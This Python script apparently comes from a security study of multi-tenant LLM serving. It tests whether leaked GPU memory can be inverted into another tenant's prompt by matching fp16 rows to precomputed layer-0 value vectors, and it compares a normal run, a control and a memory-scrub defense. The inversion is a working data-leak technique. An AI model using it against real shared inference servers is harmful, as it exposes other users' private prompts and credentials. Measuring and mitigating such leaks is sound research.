"""
kv_inversion.py — Can an attacker turn leaked KV-cache bytes back into the prompt?

Earlier tests showed tenant A's KV cache stays in memory the next allocation receives
(two_tenant_leak.py). This asks whether those bytes ARE the prompt. The attacker:

  * gets the same freed memory as the presence probe (uninitialised allocations of the
    freed block sizes), but IGNORES token IDs: only fp16 data is used;
  * knows the public model weights, so precomputes, for every vocabulary token, the
    layer-0 VALUE vector of each KV head: v_proj(input_layernorm(embed(token))). In
    Qwen2.5 layer-0 values carry no position information (RoPE is applied to keys only),
    so the vector depends on the token alone;
  * scans the leaked memory as rows of head_dim fp16 values at 2*head_dim-byte
    alignment, matches each row to its nearest table entry (cosine similarity), and
    keeps matches above THRESHOLD;
  * reads consecutive matched rows as a token sequence and decodes it.

Success: tenant A's secret appears verbatim in the decoded text. Also reported: the share
of A's prompt tokens recovered in order (longest matching subsequences).

Conditions: none (normal server), control (A never runs), scrub (TenantIsolation on).

    python kv_inversion.py --condition none --n-trials 30
"""

from __future__ import annotations

import argparse
import difflib
import json
import time

import numpy as np
import torch
from transformers import AutoModelForCausalLM, AutoTokenizer

from two_tenant_leak import RESULTS, chat_ids, inactive_block_sizes, new_secret, probe, run_tenant_a
from defenses import make_defense

THRESHOLD = 0.99          # cosine similarity for a row to count as a token
PROMPT = "My bank account PIN is {s}. Remember it and confirm you saved it."


@torch.inference_mode()
def value_table(model) -> torch.Tensor:
    """[kv_heads, vocab, head_dim] layer-0 value vectors, unit-normalised (fp16, on GPU)."""
    layer = model.model.layers[0]
    emb = model.model.embed_tokens.weight
    hd = model.config.hidden_size // model.config.num_attention_heads
    nkv = model.config.num_key_value_heads
    out = []
    for i in range(0, emb.shape[0], 8192):
        v = layer.self_attn.v_proj(layer.input_layernorm(emb[i:i + 8192]))
        out.append(v.view(-1, nkv, hd))
    t = torch.cat(out).permute(1, 0, 2).float()
    return torch.nn.functional.normalize(t, dim=-1).half()


@torch.inference_mode()
def invert(raw: bytes, table: torch.Tensor) -> list[list[int]]:
    """Return runs of consecutive matched rows as token-ID sequences."""
    nkv, vocab, hd = table.shape
    row_bytes = hd * 2
    n = len(raw) // row_bytes
    if n == 0:
        return []
    rows = torch.frombuffer(bytearray(raw[: n * row_bytes]), dtype=torch.float16).view(n, hd)
    ok = torch.isfinite(rows).all(1) & (rows.abs().amax(1) < 1e3) & (rows.abs().amax(1) > 0)
    idx = ok.nonzero().flatten()
    best_tok = torch.full((n,), -1, dtype=torch.long)
    best_sim = torch.zeros(n)
    for i in range(0, idx.numel(), 1024):
        sel = idx[i:i + 1024]
        r = torch.nn.functional.normalize(rows[sel].cuda().float(), dim=-1).half()
        for h in range(nkv):
            s, t = (r @ table[h].T).max(1)
            s, t = s.float().cpu(), t.cpu()
            better = s > best_sim[sel]
            best_sim[sel[better]] = s[better]
            best_tok[sel[better]] = t[better]
    hit = (best_sim >= THRESHOLD).numpy()
    toks = best_tok.numpy()
    runs, cur, prev = [], [], -2
    for j in np.flatnonzero(hit):
        if j != prev + 1 and cur:
            runs.append(cur); cur = []
        cur.append(int(toks[j])); prev = j
    if cur:
        runs.append(cur)
    return [r for r in runs if len(r) >= 3]


def recovered_share(prompt_ids: list[int], runs: list[list[int]]) -> float:
    """Share of the prompt's tokens covered by matching blocks of any recovered run."""
    covered = set()
    for r in runs:
        for m in difflib.SequenceMatcher(None, prompt_ids, r, autojunk=False).get_matching_blocks():
            if m.size >= 3:
                covered.update(range(m.a, m.a + m.size))
    return len(covered) / max(len(prompt_ids), 1)


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--model", default="Qwen/Qwen2.5-0.5B-Instruct")
    ap.add_argument("--condition", choices=["none", "control"], required=True)
    ap.add_argument("--defense", default="none", help="none | scrub")
    ap.add_argument("--n-trials", type=int, default=30)
    ap.add_argument("--seed", type=int, default=0)
    ap.add_argument("--out-dir", default=str(RESULTS))
    a = ap.parse_args()
    defense = make_defense(a.defense)
    rng = np.random.default_rng(a.seed)
    tok = AutoTokenizer.from_pretrained(a.model)
    model = AutoModelForCausalLM.from_pretrained(a.model, torch_dtype=torch.float16).cuda().eval()
    table = value_table(model)
    ts = time.strftime("%Y%m%dT%H%M%SZ", time.gmtime())
    tag = "" if a.defense == "none" else f"{a.defense}_"
    out = f"{a.out_dir}/kvinv_{tag}{a.condition}_{ts}.jsonl"
    with open(out, "w", encoding="utf-8") as f:
        for trial in range(a.n_trials):
            secret = new_secret()
            _, enc = chat_ids(tok, PROMPT.format(s=secret))
            prompt_ids = enc["input_ids"][0].tolist()
            if a.condition != "control":
                with defense.tenant("a"):
                    run_tenant_a(model, tok, secret, rng)
                defense.end_request("a")
            sizes = inactive_block_sizes()
            with defense.tenant("b"):
                raw, _ = probe(sizes if sizes else [64 << 20])
            t0 = time.time()
            runs = invert(raw, table)
            texts = [tok.decode(r) for r in runs]
            rec = {"trial": trial, "condition": a.condition, "defense": a.defense,
                   "probe_bytes": len(raw), "runs": len(runs),
                   "rows_matched": sum(len(r) for r in runs),
                   "secret_recovered": any(secret in t for t in texts),
                   "prompt_tokens": len(prompt_ids),
                   "prompt_share_recovered": recovered_share(prompt_ids, runs),
                   "longest_run_text": max(texts, key=len)[:300] if texts else "",
                   "invert_s": round(time.time() - t0, 2)}
            del raw
            defense.end_trial()
            f.write(json.dumps(rec) + "\n"); f.flush()
            print(f"[{a.condition}/{a.defense} {trial + 1}/{a.n_trials}] secret={rec['secret_recovered']} "
                  f"share={rec['prompt_share_recovered']:.2f} runs={rec['runs']} "
                  f"text={rec['longest_run_text'][:80]!r}", flush=True)
    print("wrote", out)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
